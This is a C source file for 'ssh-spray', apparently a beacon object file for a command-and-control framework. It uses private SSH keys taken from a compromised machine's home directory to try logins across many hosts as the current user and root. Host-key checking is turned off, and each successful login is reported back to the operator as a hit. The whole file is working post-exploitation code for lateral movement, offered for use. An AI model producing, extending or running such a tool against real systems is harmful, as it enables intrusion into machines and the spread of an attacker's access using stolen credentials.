/*
 * ssh-spray - try SSH key/user combinations against targets (prints hits only).
 *
 * Args (packed): str:targets, optional str:users, optional str:keys
 *   targets: comma or newline separated hostnames/IPs
 *   users:   comma separated (default: current user, root)
 *   keys:    comma separated key paths (default: ~/.ssh/id_ed25519, id_rsa, id_ecdsa)
 *
 * Does not open sessions or register agents with the teamserver.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pwd.h>
#include <sys/wait.h>
#include <fcntl.h>
#include "beacon.h"

#define MAX_TARGETS  256
#define MAX_USERS    32
#define MAX_KEYS     16
#define MAX_ATTEMPTS 512
#define DEF_TIMEOUT  4

static void trim(char* s)
{
    if ( !s )
        return;
    size_t n = strlen(s);
    while ( n > 0 && (s[n - 1] == ' ' || s[n - 1] == '\t' || s[n - 1] == '\n' || s[n - 1] == '\r') )
        s[--n] = '\0';
    char* p = s;
    while ( *p == ' ' || *p == '\t' )
        p++;
    if ( p != s )
        memmove(s, p, strlen(p) + 1);
}

static int split_list(char* buf, char* out[], int max, int split_newline)
{
    int n = 0;
    char* save = NULL;
    const char* seps = split_newline ? ",\n\r" : ",";
    for ( char* tok = strtok_r(buf, seps, &save); tok && n < max; tok = strtok_r(NULL, seps, &save) ) {
        trim(tok);
        if ( tok[0] )
            out[n++] = tok;
    }
    return n;
}

static void default_home(char* home, size_t sz)
{
    char* env = getenv("HOME");
    if ( env && env[0] ) {
        strncpy(home, env, sz - 1);
        return;
    }
    struct passwd* pw = getpwuid(geteuid());
    if ( pw && pw->pw_dir )
        strncpy(home, pw->pw_dir, sz - 1);
    else
        strncpy(home, "/root", sz - 1);
}

static int try_ssh(const char* key, const char* user, const char* host, int port, int timeout)
{
    if ( access(key, R_OK) != 0 )
        return 0;

    int devnull = open("/dev/null", O_RDWR);
    if ( devnull < 0 )
        return 0;

    pid_t pid = fork();
    if ( pid < 0 ) {
        close(devnull);
        return 0;
    }

    if ( pid == 0 ) {
        dup2(devnull, STDOUT_FILENO);
        dup2(devnull, STDERR_FILENO);
        if ( devnull > STDERR_FILENO )
            close(devnull);

        char port_s[16];
        snprintf(port_s, sizeof(port_s), "%d", port);
        (void)timeout;

        char target[512];
        snprintf(target, sizeof(target), "%s@%s", user, host);

        execl("/usr/bin/ssh", "ssh",
              "-q",
              "-i", key,
              "-o", "BatchMode=yes",
              "-o", "StrictHostKeyChecking=no",
              "-o", "UserKnownHostsFile=/dev/null",
              "-o", "ConnectTimeout=3",
              "-p", port_s,
              target,
              "/bin/true",
              (char*)NULL);
        _exit(127);
    }

    close(devnull);
    int status = 0;
    if ( waitpid(pid, &status, 0) != pid )
        return 0;
    return WIFEXITED(status) && WEXITSTATUS(status) == 0;
}

void go(char* args, int len)
{
    char  targets_buf[4096] = {0};
    char  users_buf[1024]   = {0};
    char  keys_buf[2048]    = {0};
    char* targets_arg = NULL;
    char* users_arg   = NULL;
    char* keys_arg    = NULL;

    if ( len > 0 ) {
        datap parser;
        BeaconDataParse(&parser, args, len);
        char* s = BeaconDataExtract(&parser, NULL);
        if ( s && s[0] ) {
            strncpy(targets_buf, s, sizeof(targets_buf) - 1);
            targets_arg = targets_buf;
        }
        if ( BeaconDataLength(&parser) > 0 ) {
            s = BeaconDataExtract(&parser, NULL);
            if ( s && s[0] ) {
                strncpy(users_buf, s, sizeof(users_buf) - 1);
                users_arg = users_buf;
            }
        }
        if ( BeaconDataLength(&parser) > 0 ) {
            s = BeaconDataExtract(&parser, NULL);
            if ( s && s[0] ) {
                strncpy(keys_buf, s, sizeof(keys_buf) - 1);
                keys_arg = keys_buf;
            }
        }
    }

    if ( !targets_arg || !targets_arg[0] ) {
        BeaconPrintf(CALLBACK_ERROR,
            "usage: ssh-spray <hosts> [users] [keys]\n"
            "  hosts: comma/newline separated\n"
            "  users: comma separated (default: you,root)\n"
            "  keys:  comma separated paths (default: ~/.ssh/id_ed25519,id_rsa,id_ecdsa)\n");
        return;
    }

    char* targets[MAX_TARGETS];
    int   n_targets = split_list(targets_arg, targets, MAX_TARGETS, 1);
    if ( n_targets == 0 ) {
        BeaconPrintf(CALLBACK_ERROR, "ssh-spray: no targets parsed\n");
        return;
    }

    char  users_storage[1024];
    char* users[MAX_USERS];
    int   n_users = 0;
    if ( users_arg && users_arg[0] ) {
        strncpy(users_storage, users_arg, sizeof(users_storage) - 1);
        n_users = split_list(users_storage, users, MAX_USERS, 0);
    }
    if ( n_users == 0 ) {
        struct passwd* pw = getpwuid(geteuid());
        if ( pw && pw->pw_name )
            users[n_users++] = pw->pw_name;
        users[n_users++] = "root";
    }

    char  home[512];
    char  keys_storage[2048];
    char* keys[MAX_KEYS];
    int   n_keys = 0;
    default_home(home, sizeof(home));

    if ( keys_arg && keys_arg[0] ) {
        strncpy(keys_storage, keys_arg, sizeof(keys_storage) - 1);
        n_keys = split_list(keys_storage, keys, MAX_KEYS, 0);
    } else {
        static char k0[768], k1[768], k2[768];
        snprintf(k0, sizeof(k0), "%s/.ssh/id_ed25519", home);
        snprintf(k1, sizeof(k1), "%s/.ssh/id_rsa", home);
        snprintf(k2, sizeof(k2), "%s/.ssh/id_ecdsa", home);
        keys[n_keys++] = k0;
        keys[n_keys++] = k1;
        keys[n_keys++] = k2;
    }

    int attempts = 0;
    int hits     = 0;

    BeaconPrintf(CALLBACK_OUTPUT,
        "ssh-spray: %d host(s), %d user(s), %d key(s) (BatchMode, max %d tries)\n\n",
        n_targets, n_users, n_keys, MAX_ATTEMPTS);

    for ( int ti = 0; ti < n_targets && attempts < MAX_ATTEMPTS; ti++ ) {
        for ( int ui = 0; ui < n_users && attempts < MAX_ATTEMPTS; ui++ ) {
            for ( int ki = 0; ki < n_keys && attempts < MAX_ATTEMPTS; ki++ ) {
                attempts++;
                if ( try_ssh(keys[ki], users[ui], targets[ti], 22, DEF_TIMEOUT) ) {
                    hits++;
                    BeaconPrintf(CALLBACK_OUTPUT, "[HIT] %s@%s  key=%s\n",
                                 users[ui], targets[ti], keys[ki]);
                }
            }
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n%d hit(s) in %d attempt(s)\n", hits, attempts);
    if ( attempts >= MAX_ATTEMPTS )
        BeaconPrintf(CALLBACK_OUTPUT, "(stopped at %d attempts)\n", MAX_ATTEMPTS);
}